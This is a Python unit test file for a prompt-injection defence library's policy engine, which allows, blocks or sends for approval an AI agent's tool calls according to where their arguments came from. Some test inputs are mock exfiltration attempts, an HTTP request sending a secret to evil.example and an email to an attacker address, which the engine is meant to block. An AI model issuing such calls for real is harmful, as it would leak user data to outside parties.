"""Policy engine: each check type, allow / block / needs-approval."""

from __future__ import annotations

import unittest

from promptshield.policy import Decision, Policy, PolicyCheck, PolicyEngine, ToolCall
from promptshield.taint import EMAIL, USER, WEB, Tainted


class TestDefaultPolicies(unittest.TestCase):
    def setUp(self) -> None:
        self.engine = PolicyEngine.load()

    def test_send_email_untrusted_recipient_blocked(self) -> None:
        call = ToolCall("send_email", {"to": Tainted("attacker@evil.example", {EMAIL}), "body": "x"})
        self.assertEqual(self.engine.evaluate(call).decision, Decision.BLOCK)

    def test_send_email_trusted_recipient_allowed(self) -> None:
        call = ToolCall("send_email", {"to": Tainted("boss@example.com", {USER}), "body": "x"})
        self.assertEqual(self.engine.evaluate(call).decision, Decision.ALLOW)

    def test_delete_file_needs_approval(self) -> None:
        self.assertEqual(self.engine.evaluate(ToolCall("delete_file", {"path": "a"})).decision,
                         Decision.NEEDS_APPROVAL)

    def test_http_get_non_allowlisted_blocked(self) -> None:
        call = ToolCall("http_get", {"url": Tainted("https://evil.example/x?d=secret", {USER})})
        self.assertEqual(self.engine.evaluate(call).decision, Decision.BLOCK)

    def test_http_get_allowlisted_allowed(self) -> None:
        call = ToolCall("http_get", {"url": Tainted("https://github.com/repo", {USER})})
        self.assertEqual(self.engine.evaluate(call).decision, Decision.ALLOW)

    def test_run_shell_blocked(self) -> None:
        self.assertTrue(self.engine.evaluate(ToolCall("run_shell", {"cmd": "ls"})).blocked)

    def test_transfer_funds_untrusted_recipient_blocked(self) -> None:
        # BLOCK (untrusted recipient) beats NEEDS_APPROVAL: most restrictive wins.
        call = ToolCall("transfer_funds", {"to": Tainted("ACC-999", {WEB}), "amount": 100})
        self.assertEqual(self.engine.evaluate(call).decision, Decision.BLOCK)

    def test_transfer_funds_trusted_recipient_needs_approval(self) -> None:
        call = ToolCall("transfer_funds", {"to": Tainted("ACC-1", {USER}), "amount": 100})
        self.assertEqual(self.engine.evaluate(call).decision, Decision.NEEDS_APPROVAL)

    def test_reasons_present(self) -> None:
        call = ToolCall("send_email", {"to": Tainted("a@evil.example", {EMAIL})})
        self.assertTrue(self.engine.evaluate(call).reasons)

    def test_unknown_tool_allowed_by_default(self) -> None:
        # No policy names it: default allow (the engine is an allowlist of *checks*).
        self.assertTrue(self.engine.evaluate(ToolCall("get_weather", {"city": "Cairo"})).allowed)


class TestCheckTypes(unittest.TestCase):
    def test_arg_not_from_specific_source(self) -> None:
        engine = PolicyEngine([Policy("x", [PolicyCheck("arg_not_from", args=["a"], sources=["email"])])])
        self.assertTrue(engine.evaluate(ToolCall("x", {"a": Tainted("v", {EMAIL})})).blocked)
        # A different untrusted source is allowed by this (narrow) check.
        self.assertTrue(engine.evaluate(ToolCall("x", {"a": Tainted("v", {WEB})})).allowed)

    def test_wildcard_policy_applies_to_all(self) -> None:
        engine = PolicyEngine([Policy("*", [PolicyCheck("require_approval")])])
        self.assertEqual(engine.evaluate(ToolCall("anything", {})).decision, Decision.NEEDS_APPROVAL)

    def test_arg_not_untrusted_all_args(self) -> None:
        # Empty args list means "any argument".
        engine = PolicyEngine([Policy("x", [PolicyCheck("arg_not_untrusted")])])
        self.assertTrue(engine.evaluate(ToolCall("x", {"whatever": Tainted("v", {WEB})})).blocked)
        self.assertTrue(engine.evaluate(ToolCall("x", {"whatever": Tainted("v", {USER})})).allowed)

    def test_domain_allowlist_in_plain_string(self) -> None:
        engine = PolicyEngine([Policy("x", [PolicyCheck("domain_allowlist", args=["u"],
                                                        allow_domains=["example.com"])])])
        self.assertTrue(engine.evaluate(ToolCall("x", {"u": "go to https://bad.test/x"})).blocked)
        self.assertTrue(engine.evaluate(ToolCall("x", {"u": "go to https://example.com/x"})).allowed)


if __name__ == "__main__":
    unittest.main()
